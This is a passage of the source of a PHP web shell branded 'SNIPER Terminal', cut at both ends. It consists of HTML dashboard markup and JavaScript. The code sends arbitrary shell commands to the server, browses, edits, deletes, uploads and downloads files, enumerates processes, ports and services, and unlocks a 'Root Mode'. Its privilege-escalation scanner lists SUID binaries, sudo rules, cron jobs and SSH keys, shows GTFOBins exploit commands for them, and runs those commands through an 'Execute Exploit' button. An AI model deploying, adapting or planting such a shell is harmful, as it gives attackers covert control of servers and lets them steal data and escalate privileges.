                        <div style="font-size:.8rem;color:var(--muted);margin-top:4px;">running system-wide</div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fab fa-php"></i> Runtime</h3>
                        <div class="stat-value sm-val">PHP <?php echo htmlspecialchars(PHP_VERSION); ?></div>
                        <div style="font-size:.8rem;color:var(--muted);margin-top:4px;"><?php echo htmlspecialchars(PHP_SAPI); ?></div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-memory"></i> Memory</h3>
                        <div style="display:flex;justify-content:space-between;font-size:0.85rem;color:var(--muted);margin-bottom:4px;">
                            <span id="rtMemUsed"><?php echo formatBytes($memory_usage); ?> used</span>
                            <span id="rtMemPeak"><?php echo formatBytes($memory_peak); ?> peak</span>
                        </div>
                        <div class="progress-bar">
                            <div class="progress-fill" id="rtMemBar" style="width:<?php echo min(100, round($memory_percent)); ?>%;background:linear-gradient(90deg,var(--primary),var(--accent));"></div>
                        </div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-hdd"></i> Disk</h3>
                        <div style="display:flex;justify-content:space-between;font-size:0.85rem;color:var(--muted);margin-bottom:4px;">
                            <span><?php echo formatBytes($disk_used); ?> used</span>
                            <span><?php echo formatBytes($disk_total); ?> total</span>
                        </div>
                        <div class="progress-bar">
                            <div class="progress-fill" style="width:<?php echo min(100, round($disk_percent)); ?>%;background:linear-gradient(90deg,var(--warning),#ff6d00);"></div>
                        </div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-microchip"></i> CPU Load</h3>
                        <div class="stat-value" id="rtCpu"><?php echo number_format($cpu_load_avg, 2); ?></div>
                        <div style="font-size:0.8rem;color:var(--muted);margin-top:4px;">1-min average · <span id="rtLive" style="color:var(--success);">live</span></div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-hourglass-half"></i> Uptime</h3>
                        <div class="stat-value" id="rtUptime" style="font-size:1.3rem;">
                            <?php echo $uptime_sec > 0 ? formatUptime($uptime_sec) : 'N/A'; ?>
                        </div>
                        <div style="font-size:0.8rem;color:var(--muted);margin-top:4px;">Server uptime</div>
                    </div>
                </div>
            </div>

            <!-- Advanced System Information -->
            <div class="card card-full">
                <h2 class="card-title"><i class="fas fa-network-wired"></i> System Information</h2>
                <div class="si-tabs">
                    <?php
                    $tabs = [
                        'processes' => ['Processes', 'fa-tasks', $sysinfo_processes],
                        'net'       => ['Interfaces', 'fa-ethernet', $sysinfo_net],
                        'ports'     => ['Open Ports', 'fa-plug', $sysinfo_ports],
                        'services'  => ['Services', 'fa-cogs', $sysinfo_services],
                        'php'       => ['PHP / Server', 'fa-code', null],
                    ];
                    $first = true;
                    foreach ($tabs as $key => [$label, $icon, $data]):
                    ?>
                    <button type="button" class="tab-btn <?php echo $first ? 'tab-active' : ''; ?>" data-tab="<?php echo $key; ?>" onclick="switchTab('<?php echo $key; ?>')">
                        <i class="fas <?php echo $icon; ?>"></i> <?php echo $label; ?>
                    </button>
                    <?php $first = false; endforeach; ?>
                </div>

                <?php
                $first = true;
                foreach ($tabs as $key => [$label, $icon, $data]):
                ?>
                <div class="tab-pane <?php echo $first ? '' : 'hidden'; ?>" id="pane-<?php echo $key; ?>">
                    <?php if ($key === 'php'): ?>
                        <div class="si-grid">
                            <div class="perm-item"><span class="k">Server</span><span class="v"><?php echo htmlspecialchars($sysinfo_server); ?></span></div>
                            <div class="perm-item"><span class="k">PHP Version</span><span class="v"><?php echo htmlspecialchars(PHP_VERSION); ?></span></div>
                            <div class="perm-item"><span class="k">Loaded Extensions</span><span class="v" style="font-size:0.7rem;"><?php echo htmlspecialchars($sysinfo_exts); ?></span></div>
                            <div class="perm-item"><span class="k">Disabled Functions</span><span class="v"><?php echo htmlspecialchars(ini_get('disable_functions') ?: 'none'); ?></span></div>
                            <div class="perm-item"><span class="k">Max Upload</span><span class="v"><?php echo htmlspecialchars(ini_get('upload_max_filesize')); ?></span></div>
                            <div class="perm-item"><span class="k">Memory Limit</span><span class="v"><?php echo htmlspecialchars(ini_get('memory_limit')); ?></span></div>
                        </div>
                    <?php elseif ($data === null): ?>
                        <pre class="si-pre">// Command unavailable on this system</pre>
                    <?php else: ?>
                        <table class="si-table"><tbody>
                        <?php foreach (explode("\n", $data) as $line): ?>
                            <tr><td><?php echo htmlspecialchars(preg_replace('/\s+/', '  ', trim($line))); ?></td></tr>
                        <?php endforeach; ?>
                        </tbody></table>
                    <?php endif; ?>
                </div>
                <?php $first = false; endforeach; ?>
            </div>
        </div>

        <footer>
            <p>SNIPER Terminal · For authorized / educational use only</p>
        </footer>
    </div>
    <script>
        // Matrix rain
        const canvas = document.getElementById('matrixCanvas');
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$#@%&*";
        const fontSize = 14;
        const columns = canvas.width / fontSize;
        const drops = Array.from({ length: columns }, () => Math.floor(Math.random() * canvas.height / fontSize));

        function drawMatrix() {
            ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
            ctx.fillRect(0, 0, canvas.width, canvas.height);
            ctx.fillStyle = '#ff0033';
            ctx.font = fontSize + 'px monospace';
            for (let i = 0; i < drops.length; i++) {
                const text = chars.charAt(Math.floor(Math.random() * chars.length));
                ctx.fillText(text, i * fontSize, drops[i] * fontSize);
                if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
                drops[i]++;
            }
        }
        setInterval(drawMatrix, 40);

        function updateClock() {
            document.getElementById('clock').textContent = new Date().toLocaleTimeString();
        }
        setInterval(updateClock, 1000);
        updateClock();

        window.addEventListener('resize', () => {
            canvas.width = window.innerWidth;
            canvas.height = window.innerHeight;
        });

        // ============================================
        // SINGLE-PANE TERMINAL
        // ============================================
        const termPane    = document.getElementById('terminalPane');
        const termScroll  = document.getElementById('termScroll');
        const termBuffer  = document.getElementById('termBuffer');
        const termCmdEl   = document.getElementById('termCmd');
        const termModes   = ['', 'term-tall', 'term-max'];
        const termIcons   = ['expand-alt', 'angle-double-up', 'compress-alt'];
        let   termCwd     = document.getElementById('workDirInput').value || '/';
        let   termHist    = [];
        let   termHistIdx = 0;
        let   termFs      = parseFloat(localStorage.getItem('sniper_term_fs') || '0.9');
        if (!(termFs >= 0.55 && termFs <= 2)) termFs = 0.9;
        let   termModeIdx = parseInt(localStorage.getItem('sniper_term_mode') || '0');
        if (!(termModeIdx >= 0 && termModeIdx < termModes.length)) termModeIdx = 0;

        function shortPath(p) {
            return String(p).replace(/^\/home\/[^/]+/, '~').replace(/\/+$/, '') || '/';
        }
        function updatePrompt() {
            document.getElementById('termPrompt').textContent =
                'sniper:' + (shortPath(termCwd) === '' ? '/' : shortPath(termCwd)) + '$';
        }
        function termAppend(text, cls) {
            const d = document.createElement('div');
            d.className = cls || 'term-out';
            d.textContent = text;
            termBuffer.appendChild(d);
            termScroll.scrollTop = termScroll.scrollHeight;
        }
        function applyTermFs() {
            termScroll.style.fontSize = termFs + 'rem';
            document.querySelector('.term-prompt').style.fontSize = termFs + 'rem';
            termCmdEl.style.fontSize = termFs + 'rem';
            localStorage.setItem('sniper_term_fs', String(termFs));
        }
        function termFont(delta) {
            termFs = Math.min(2, Math.max(0.55, +(termFs + delta * 0.1).toFixed(2)));
            applyTermFs();
        }
        function termCycle() {
            termModes.forEach(m => termPane.classList.remove(m));
            termModeIdx = (termModeIdx + 1) % termModes.length;
            if (termModes[termModeIdx]) termPane.classList.add(termModes[termModeIdx]);
            localStorage.setItem('sniper_term_mode', String(termModeIdx));
            setTermSizeIcon();
        }
        function setTermSizeIcon() {
            document.getElementById('termSizeBtn').innerHTML =
                '<i class="fas fa-' + termIcons[termModeIdx] + '"></i>';
        }
        function termClear() {
            termBuffer.innerHTML = '';
            termAppend('sniper:~$ screen cleared.', 'term-out');
        }

        async function termRun() {
            const raw = termCmdEl.value.replace(/\s+$/, '');
            if (!raw.trim()) { termCmdEl.value = ''; return; }
            termAppend(document.getElementById('termPrompt').textContent + ' ' + raw, 'term-line-cmd');
            termCmdEl.value = '';
            termCmdEl.style.height = 'auto';
            try {
                const resp = await fetch('?ajax=term_exec', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ command: raw, work_dir: termCwd })
                });
                const j = await resp.json();
                if (!j.ok) {
                    termAppend('ERROR: ' + (j.error || 'execution failed'), 'term-out');
                } else {
                    if (j.output && j.output.trim() !== '') termAppend(j.output.replace(/\n$/, ''), 'term-out');
                    if (j.viewer && typeof openFileViewer === 'function') openFileViewer(j.viewer);
                    if (j.cwd && j.cwd !== termCwd) {
                        termCwd = j.cwd;
                        document.getElementById('workDirInput').value = j.cwd;
                        updatePrompt();
                    }
                }
            } catch (e) {
                termAppend('ERROR: network failure — ' + e, 'term-out');
            }
            if (termHist[termHist.length - 1] !== raw) {
                termHist.push(raw);
                if (termHist.length > 200) termHist.shift();
            }
            termHistIdx = termHist.length;
        }

        termCmdEl.addEventListener('keydown', function(e) {
            if (e.key === 'Enter' && !e.shiftKey) { e.preventDefault(); termRun(); return; }
            if (e.key === 'ArrowUp' && !e.shiftKey) {
                e.preventDefault();
                if (termHist.length > 0) {
                    termHistIdx = Math.max(0, termHistIdx - 1);
                    termCmdEl.value = termHist[termHistIdx] || '';
                }
                return;
            }
            if (e.key === 'ArrowDown' && !e.shiftKey) {
                e.preventDefault();
                if (termHistIdx < termHist.length - 1) {
                    termHistIdx++;
                    termCmdEl.value = termHist[termHistIdx];
                } else {
                    termHistIdx = termHist.length;
                    termCmdEl.value = '';
                }
                return;
            }
            if (e.key === 'l' && e.ctrlKey) { e.preventDefault(); termClear(); return; }
        });
        termCmdEl.addEventListener('input', () => {
            termCmdEl.style.height = 'auto';
            termCmdEl.style.height = Math.min(termCmdEl.scrollHeight, 160) + 'px';
        });
        termPane.addEventListener('click', () => termCmdEl.focus());
        document.addEventListener('keydown', e => {
            if (e.key === 'Escape' && termPane.classList.contains('term-max')) {
                termModeIdx = 0;
                termPane.classList.remove('term-max');
                localStorage.setItem('sniper_term_mode', '0');
                setTermSizeIcon();
            }
        });

        (function initTerm() {
            const w = document.getElementById('termWelcome');
            if (w && w.textContent.trim() !== '') termAppend(w.textContent.replace(/\n+$/, ''), 'term-out');
            applyTermFs();
            if (termModes[termModeIdx]) termPane.classList.add(termModes[termModeIdx]);
            setTermSizeIcon();
            updatePrompt();
            termCmdEl.focus();
        })();

        function changeDir(path) {
            document.getElementById('workDirInput').value = path;
            document.getElementById('commandForm').submit();
        }
        function handleDirChange() {
            const select = document.getElementById('dirSelect');
            changeDir(select.options[select.selectedIndex].value);
        }

        // ============================================
        // FILE VIEWER MODAL
        // ============================================
        const fileData = {
            path: <?php echo json_encode(isset($view_path) ? $view_path : ''); ?>,
            name: <?php echo json_encode($view_file_name); ?>,
            size: <?php echo json_encode($view_file_size); ?>,
            perms: <?php echo json_encode($view_file_perms); ?>,
            content: <?php echo json_encode($view_file_content); ?>,
            info: <?php echo json_encode(isset($view_file_info) ? $view_file_info : null); ?>,
            writable: <?php echo json_encode(isset($view_path) && is_file($view_path ?? '') ? is_writable($view_path) : false); ?>
        };

        let originalContent = '';
        let isEditing = false;

        function openFileViewer(path) {
            const url = new URL(window.location.href);
            url.searchParams.set('work_dir', document.getElementById('workDirInput').value);
            url.searchParams.set('view_file', path);
            window.location.href = url.toString();
        }

        function showFileModal(data) {
            document.getElementById('modalFileName').textContent = data.name || 'Unknown';
            document.getElementById('modalFilePath').textContent = data.path || '';
            const sizeEl = document.getElementById('modalFileSize');
            const permsEl = document.getElementById('modalFilePerms');
            sizeEl.textContent = data.size !== undefined ? formatBytesJS(data.size) : '';
            permsEl.textContent = data.perms ? ('perm: ' + data.perms + (data.writable ? ' [writable]' : ' [read-only]')) : '';
            const contentEl = document.getElementById('modalContent');
            const imgWrap = document.getElementById('modalImgWrap');
            const isImage = data.info && typeof data.info.mime === 'string' && data.info.mime.startsWith('image/');
            if (isImage) {
                contentEl.style.display = 'none';
                imgWrap.style.display = 'flex';
                document.getElementById('modalImg').src =
                    '?raw_file=' + encodeURIComponent(data.path) + '&t=' + Date.now();
                document.getElementById('btnEdit').disabled = true;
                document.getElementById('btnEdit').style.opacity = '0.4';
                document.getElementById('modalLineCount').textContent = '[image preview · ' + formatBytesJS(data.size || 0) + ']';
            } else {
                imgWrap.style.display = 'none';
                contentEl.style.display = 'block';
                contentEl.textContent = data.content || '// Empty file';
                const lines = (data.content || '').split('\n').length;
                document.getElementById('modalLineCount').textContent = lines + ' lines · ' + formatBytesJS(new Blob([data.content || '']).size);
                const btnEdit = document.getElementById('btnEdit');
                if (data.writable === false || (data.content && data.content.startsWith('// [Binary File'))) {
                    btnEdit.disabled = true;
                    btnEdit.style.opacity = '0.4';
                    btnEdit.title = 'File is not editable';
                } else {
                    btnEdit.disabled = false;
                    btnEdit.style.opacity = '1';
                    btnEdit.title = '';
                }
            }
            isEditing = false;
            originalContent = data.content || '';
            document.getElementById('editToolbar').style.display = 'none';
            document.getElementById('saveForm').style.display = 'none';
            buildPermPanel(data.info);
            document.getElementById('fileModal').classList.add('active');
            document.body.style.overflow = 'hidden';
        }

        function closeFileModal() {
            if (isEditing && !confirm('Discard unsaved changes?')) return;
            document.getElementById('fileModal').classList.remove('active');
            document.body.style.overflow = '';
            const url = new URL(window.location.href);
            url.searchParams.delete('view_file');
            history.replaceState({}, '', url.toString());
        }

        function downloadCurrentFile() {
            if (!fileData.path) return;
            const url = new URL(window.location.href);
            url.searchParams.set('download_file', fileData.path);
            url.searchParams.delete('view_file');
            window.location.href = url.toString();
        }

        function startEditFile() {
            if (!fileData.path || isEditing) return;
            if (fileData.content && fileData.content.startsWith('// [Binary File')) {
                alert('Binary files cannot be edited here');
                return;
            }
            isEditing = true;
            const pre = document.getElementById('modalContent');
            originalContent = pre.textContent === '// Empty file' ? '' : pre.textContent;
            document.getElementById('editPathInput').value = fileData.path;
            document.getElementById('editFileNameLabel').textContent = fileData.name || 'file';
            const ta = document.getElementById('editTextarea');
            ta.value = originalContent;
            pre.style.display = 'none';
            document.getElementById('saveForm').style.display = 'flex';
            document.getElementById('editToolbar').style.display = 'flex';
            setTimeout(() => ta.focus(), 50);
        }

        function cancelEdit() {
            if (!confirm('Discard changes?')) return;
            exitEditMode();
        }

        function exitEditMode() {
            isEditing = false;
            document.getElementById('saveForm').style.display = 'none';
            document.getElementById('editTextarea').value = '';
            document.getElementById('modalContent').style.display = 'block';
            document.getElementById('editToolbar').style.display = 'none';
        }

        document.getElementById('saveForm').addEventListener('submit', () => {
            if (!isEditing) {
                event.preventDefault();
                return false;
            }
            document.getElementById('editPathInput').value = fileData.path || '';
        });

        document.getElementById('editTextarea').addEventListener('keydown', e => {
            if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 's') {
                e.preventDefault();
                document.getElementById('saveForm').requestSubmit();
            }
            if (e.key === 'Tab') {
                e.preventDefault();
                const ta = e.target;
                const s = ta.selectionStart, en = ta.selectionEnd;
                ta.value = ta.value.slice(0, s) + '\t' + ta.value.slice(en);
                ta.selectionStart = ta.selectionEnd = s + 1;
            }
        });

        function togglePermPanel() {
            const panel = document.getElementById('permPanel');
            const visible = panel.style.display !== 'none';
            panel.style.display = visible ? 'none' : 'block';
            if (!visible && !document.getElementById('permGrid').innerHTML) {
                buildPermPanel(fileData.info);
            }
        }

        function buildPermPanel(info) {
            const grid = document.getElementById('permGrid');
            if (!info) {
                grid.innerHTML = '<div class="perm-item"><span class="k">No info available</span></div>';
                return;
            }
            const rows = [
                ['Symbolic', info.symbol], ['Octal', info.octal],
                ['Owner', info.owner + ' (' + info.owner_uid + ')'],
                ['Group', info.group + ' (' + info.group_gid + ')'],
                ['Size', formatBytesJS(info.size)], ['Type', info.type],
                ['MIME', info.mime], ['Modified', info.mtime],
                ['Changed', info.ctime],
                ['Readable', info.readable ? 'YES' : 'NO'],
                ['Writable', info.writable ? 'YES' : 'NO'],
                ['Executable', info.executable ? 'YES' : 'NO'],
            ];
            if (info.lines !== null && info.lines !== undefined) rows.push(['Lines', info.lines]);
            grid.innerHTML = rows.map(([k, v]) => {
                let cls = '';
                if (v === 'YES') cls = 'yes'; else if (v === 'NO') cls = 'no';
                return '<div class="perm-item"><span class="k">' + k + '</span><span class="v ' + cls + '">' + v + '</span></div>';
            }).join('');
            document.getElementById('chmodPathInput').value = fileData.path || '';
        }

        function copyFileContent() {
            const content = document.getElementById('modalContent').textContent;
            navigator.clipboard.writeText(content).then(() => {
                const btns = document.querySelectorAll('.modal-actions .btn-small')[0];
                const old = btns.innerHTML;
                btns.innerHTML = '<i class="fas fa-check"></i> Copied';
                setTimeout(() => btns.innerHTML = old, 1500);
            });
        }

        function formatBytesJS(bytes, precision = 2) {
            if (bytes === 0) return '0 B';
            const units = ['B', 'KB', 'MB', 'GB', 'TB'];
            const k = 1024;
            const i = Math.floor(Math.log(bytes) / Math.log(k));
            return parseFloat((bytes / Math.pow(k, i)).toFixed(precision)) + ' ' + units[i];
        }

        document.addEventListener('DOMContentLoaded', () => {
            if (fileData.content !== null && fileData.name) showFileModal(fileData);
        });

        document.addEventListener('keydown', e => {
            if (e.key === 'Escape' && document.getElementById('fileModal').classList.contains('active')) {
                if (isEditing) exitEditMode();
                else closeFileModal();
            }
        });

        document.getElementById('fileModal').addEventListener('click', e => {
            if (e.target.id === 'fileModal') closeFileModal();
        });

        window.addEventListener('message', event => {
            if (event.data && event.data.type === 'openViewer' && event.data.path) {
                const url = new URL(window.location.href);
                url.searchParams.set('view_file', event.data.path);
                url.searchParams.delete('command');
                window.location.href = url.toString();
            }
        });
        // ============================================
        // FILE OPERATIONS
        // ============================================
        function submitOps(op, target, dest) {
            document.getElementById('opsField_op').value = op;
            document.getElementById('opsField_target').value = target || '';
            document.getElementById('opsField_dest').value = dest || '';
            document.getElementById('opsForm').submit();
        }

        function jsOp(op, path) {
            if (!path) return;
            if (op === 'zip' && !confirm('Create ' + (path.split('/').pop()) + '.zip here?')) return;
            if (op === 'unzip' && !confirm('Extract this archive to a folder here?')) return;
            closeFileModalSilent();
            submitOps(op, path, '');
        }

        function jsNew(kind) {
            const label = kind === 'newfile' ? 'New file name' : 'New folder name';
            const name = prompt(label);
            if (name === null) return;
            if (!name.trim()) { alert('Name cannot be empty'); return; }
            submitOps(kind, name.trim(), document.getElementById('workDirInput').value);
        }

        function jsRename(path, currentName) {
            const newName = prompt('Rename to:', currentName);
            if (newName === null || !newName.trim() || newName === currentName) return;
            const parent = path.substring(0, path.lastIndexOf('/')) || '/';
            closeFileModalSilent();
            submitOps('rename', path, parent + '/' + newName.trim());
        }

        function jsCopyMove(mode) {
            const hint = mode === 'copy' ? 'Copy to full path/name:' : 'Move to full destination path:';
            const dest = prompt(hint, fileData.path);
            if (dest === null || !dest.trim() || dest === fileData.path) return;
            closeFileModalSilent();
            submitOps(mode, fileData.path, dest.trim());
        }

        function jsDelete(path, isDir, fromModal) {
            const label = (isDir ? 'folder' : 'file') + ': ' + path.split('/').pop();
            if (!confirm('DELETE ' + label + '?\nThis cannot be undone.')) return;
            if (fromModal) closeFileModal(true);
            else closeFileModalSilent();
            submitOps('delete', path, '');
        }

        function jsDownload(path) {
            event.stopPropagation();
            const url = new URL(window.location.href);
            url.searchParams.set('download_file', path);
            url.searchParams.delete('view_file');
            window.location.href = url.toString();
        }

        function closeFileModalSilent() {
            document.getElementById('fileModal').classList.remove('active');
            document.body.style.overflow = '';
        }

        function switchTab(key) {
            document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('tab-active'));
            document.querySelectorAll('.tab-pane').forEach(p => p.classList.add('hidden'));
            document.querySelector('.tab-btn[data-tab="' + key + '"]').classList.add('tab-active');
            document.getElementById('pane-' + key).classList.remove('hidden');
        }

        // ============================================
        // REALTIME STATS
        // ============================================
        let rtTimerFailed = false;
        function pollStats() {
            fetch('?ajax_stats=1', { headers: { 'Accept': 'application/json' } })
                .then(r => r.json())
                .then(d => {
                    document.getElementById('rtCpu').textContent = Number(d.load).toFixed(2);
                    document.getElementById('rtMemUsed').textContent = formatBytesJS(d.mem_usage) + ' used';
                    document.getElementById('rtMemPeak').textContent = formatBytesJS(d.mem_peak) + ' peak';
                    document.getElementById('rtUptime').textContent =
                        d.uptime_sec > 0 ? formatUptimeJS(d.uptime_sec) : 'N/A';
                })
                .catch(() => {
                    if (!rtTimerFailed) {
                        rtTimerFailed = true;
                        document.getElementById('rtLive').textContent = 'offline';
                        document.getElementById('rtLive').style.color = '#ff0033';
                        clearInterval(rtInterval);
                    }
                });
        }
        function formatUptimeJS(sec) {
            const d = Math.floor(sec / 86400), h = Math.floor((sec % 86400) / 3600), m = Math.floor((sec % 3600) / 60);
            return d + 'd ' + h + 'h ' + m + 'm';
        }
        const rtInterval = setInterval(pollStats, 3000);

        // ============================================
        // FILE MANAGER UX
        // ============================================
        (function(){ const c = document.getElementById('itemCount'); if (c) c.dataset.full = c.textContent; })();

        document.getElementById('searchBox').addEventListener('input', function() {
            const q = this.value.toLowerCase().trim();
            let visible = 0;
            document.querySelectorAll('#directoryGrid .directory-item').forEach(t => {
                const match = !q || (t.dataset.name || '').includes(q);
                t.style.display = match ? '' : 'none';
                if (match) visible++;
            });
            const c = document.getElementById('itemCount');
            if (c) c.textContent = q ? (visible + ' matching "' + q + '"') : c.dataset.full;
        });

        function jsToggleView() {
            const grid = document.getElementById('directoryGrid');
            grid.classList.toggle('list-mode');
            const isList = grid.classList.contains('list-mode');
            localStorage.setItem('sniper_view', isList ? 'list' : 'grid');
            document.getElementById('viewToggle').innerHTML =
                isList ? '<i class="fas fa-th"></i> View' : '<i class="fas fa-list"></i> View';
        }
        (function() {
            if (localStorage.getItem('sniper_view') === 'list') {
                document.getElementById('directoryGrid').classList.add('list-mode');
                const b = document.getElementById('viewToggle');
                if (b) b.innerHTML = '<i class="fas fa-th"></i> View';
            }
        })();

        function jsFs() {
            const card = document.getElementById('explorerCard');
            if (document.fullscreenElement) {
                document.exitFullscreen();
                card.classList.remove('fs-mode');
            } else {
                card.classList.add('fs-mode');
                if (card.requestFullscreen) card.requestFullscreen().catch(() => {});
            }
        }
        document.addEventListener('fullscreenchange', () => {
            if (!document.fullscreenElement) document.getElementById('explorerCard').classList.remove('fs-mode');
        });

        function jsDirSize(linkEl) {
            const path = linkEl.dataset.ds;
            linkEl.textContent = '[...]';
            fetch('?ajax_dirsize=' + encodeURIComponent(path))
                .then(r => r.json())
                .then(d => {
                    linkEl.textContent = '[' + formatBytesJS(d.size) + ' / ' + d.files + ' files' + (d.truncated ? '+' : '') + ']';
                })
                .catch(() => linkEl.textContent = '[err]');
        }

        function jsDupes() {
            const panel = document.getElementById('dupesPanel');
            const out = document.getElementById('dupeResults');
            panel.style.display = 'block';
            out.innerHTML = '<em><i class="fas fa-spinner fa-spin"></i> Scanning...</em>';
            fetch('?ajax_dupes=' + encodeURIComponent(document.getElementById('workDirInput').value))
                .then(r => r.json())
                .then(d => {
                    if (!d.groups || !d.groups.length) {
                        out.innerHTML = '<span style="color:var(--success)">✔ No duplicate files found</span>';
                        return;
                    }
                    const esc = s => s.replace(/&/g,'&amp;').replace(/</g,'&lt;');
                    let html = '<div class="dp-sum">' + d.total_groups + ' duplicate group(s)</div>';
                    d.groups.forEach(g => {
                        html += '<div class="dp-group"><div class="dp-gname">'
                              + esc(g.paths[0].split('/').pop()) + ' · ' + formatBytesJS(g.size) + ' · ×' + g.count + '</div>'
                              + g.paths.map(p => '<div class="dp-path">' + esc(p) + '</div>').join('')
                              + '</div>';
                    });
                    out.innerHTML = html;
                })
                .catch(() => out.innerHTML = '<span style="color:var(--accent)">Scan failed</span>');
        }

        function updateSelBar() {
            const n = document.querySelectorAll('#directoryGrid .itemCheck:checked').length;
            document.getElementById('selCountN').textContent = n;
            document.getElementById('selBar').style.display = n ? 'flex' : 'none';
        }
        document.getElementById('directoryGrid').addEventListener('change', e => {
            if (e.target.classList && e.target.classList.contains('itemCheck')) {
                e.target.closest('.directory-item').classList.toggle('sel', e.target.checked);
                updateSelBar();
            }
        });
        document.getElementById('selectAllChk').addEventListener('change', function() {
            const on = this.checked;
            document.querySelectorAll('#directoryGrid .directory-item').forEach(item => {
                if (item.style.display === 'none') return;
                const c = item.querySelector('.itemCheck');
                if (!c) return;
                c.checked = on;
                item.classList.toggle('sel', on);
            });
            updateSelBar();
        });
        function clearSelection() {
            document.querySelectorAll('#directoryGrid .itemCheck').forEach(c => {
                c.checked = false;
                c.closest('.directory-item').classList.remove('sel');
            });
            const sa = document.getElementById('selectAllChk'); if (sa) sa.checked = false;
            updateSelBar();
        }
        function collectTargets() {
            return JSON.stringify([...document.querySelectorAll('#directoryGrid .itemCheck:checked')].map(c => c.dataset.path));
        }
        function batchDeleteSelected() {
            const n = document.querySelectorAll('#directoryGrid .itemCheck:checked').length;
            if (!n || !confirm('DELETE ' + n + ' selected item(s)? This cannot be undone.')) return;
            closeFileModalSilent();
            document.getElementById('bfOp').value = 'batch_delete';
            document.getElementById('bfJson').value = collectTargets();
            document.getElementById('batchForm').submit();
        }
        function batchZipSelected() {
            const n = document.querySelectorAll('#directoryGrid .itemCheck:checked').length;
            if (!n) return;
            closeFileModalSilent();
            document.getElementById('bfOp').value = 'batch_zip';
            document.getElementById('bfJson').value = collectTargets();
            document.getElementById('batchForm').submit();
        }

        const gridEl = document.getElementById('directoryGrid');
        ['dragenter','dragover'].forEach(ev => gridEl.addEventListener(ev, e => {
            e.preventDefault();
            gridEl.classList.add('dropzone-on');
        }));
        gridEl.addEventListener('dragleave', e => {
            e.preventDefault();
            if (!e.relatedTarget || !gridEl.contains(e.relatedTarget)) gridEl.classList.remove('dropzone-on');
        });
        gridEl.addEventListener('drop', e => {
            e.preventDefault();
            gridEl.classList.remove('dropzone-on');
            const files = e.dataTransfer && e.dataTransfer.files;
            if (!files || !files.length) return;
            const input = document.getElementById('upload_input');
            try { input.files = files; } catch (_) { input.files = files; }
            document.getElementById('uploadForm').submit();
        });

        // ============================================
        // ROOT MODE
        // ============================================
        function jsRootPost(op, pw) {
            document.getElementById('rootOpF').value = op;
            if (pw !== undefined) document.getElementById('rootPwF').value = pw;
            closeFileModalSilent();
            document.getElementById('rootForm').submit();
        }
        function jsRootClick() {
            const on = document.getElementById('rootBtn').classList.contains('fm-btn-root');
            if (on) {
                if (confirm('Disable Root Mode now?')) jsRootPost('lock');
            } else {
                document.getElementById('rootModal').classList.add('active');
                setTimeout(() => document.getElementById('rootPw').focus(), 60);
            }
        }
        function jsRootUnlock() {
            const pwEl = document.getElementById('rootPw');
            const pw = pwEl.value;
            if (!pw) { pwEl.focus(); return; }
            pwEl.value = '';
            jsRootPost('unlock', pw);
        }
        function jsRootLock() {
            document.getElementById('rootModal').classList.remove('active');
            jsRootPost('lock');
        }
        document.addEventListener('keydown', e => {
            if (e.key === 'Escape' && document.getElementById('rootModal').classList.contains('active')) {
                document.getElementById('rootModal').classList.remove('active');
            }
        });
        // ============================================
        // PRIVESC SCANNER (READ-ONLY)
        // ============================================
        function jsPrivesc() {
            const panel = document.getElementById('privescPanel');
            const out = document.getElementById('privescResults');
            panel.style.display = 'block';
            out.innerHTML = '<div style="text-align:center;padding:40px;color:var(--muted);"><i class="fas fa-spinner fa-spin" style="font-size:1.5rem;"></i><br><br>Running read-only privesc scan...<br><small style="font-size:.7rem;">SUID · SGID · sudo · cron · SSH keys · capabilities · kernel · writable paths</small></div>';
            panel.scrollIntoView({ behavior: 'smooth', block: 'start' });
            fetch('?ajax_privesc=1')
                .then(r => r.json())
                .then(d => renderPrivesc(d))
                .catch(() => out.innerHTML = '<div class="pv-warning-box"><i class="fas fa-exclamation-triangle"></i> Scan failed — proc_open or shell_exec may be disabled on this server</div>');
        }

        function pvEsc(s) {
            return String(s || '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
        }

        // Exploit registry — id → {path, cmd} (avoids quote-escaping bugs in commands)
        const pvRegistry = {};
        let pvSeq = 0;

        function pvRevealExploit(id) {
            const item = pvRegistry[id];
            if (!item) return;
            if (!confirm('⚡ EXPLOIT AVAILABLE\n\n' + item.path + '\n\nThis binary has a known privilege escalation technique (GTFOBins).\n\nDo you want to see the exploit command?')) return;
            const el = document.getElementById(id);
            if (!el) return;
            el.style.display = 'block';
            el.innerHTML =
                '<div class="pv-cmd-label">Exploit Command</div>' +
                '<div class="pv-cmd-text">' + pvEsc(item.cmd) +
                '<button class="pv-copy-btn" onclick="pvCopy(this)">Copy</button></div>' +
                '<button class="pv-exec-btn" onclick="pvExecuteExploit(\'' + id + '\')">▶ Execute Exploit</button>' +
                '<div class="pv-result" id="' + id + '_res" style="display:none;"></div>';
        }

        function pvExecuteExploit(id) {
            const item = pvRegistry[id];
            if (!item) return;
            if (!confirm('🚨 EXECUTE EXPLOIT?\n\nTarget: ' + item.path + '\n\nCommand:\n' + item.cmd + '\n\n⚠️ This will RUN on the server and may modify files or change privileges.\nThis cannot be undone automatically.\n\nExploit karna hai?')) return;
            if (!confirm('FINAL CONFIRMATION\n\nThe exploit will execute NOW.\n\nContinue?')) return;
            const res = document.getElementById(id + '_res');
            const btn = event.target;
            if (res) {
                res.style.display = 'block';
                res.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Executing exploit...';
            }
            if (btn) { btn.disabled = true; btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Running...'; }
            fetch('?ajax=term_exec', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ command: item.cmd, work_dir: '/tmp' })
            })
            .then(r => r.json())
            .then(j => {
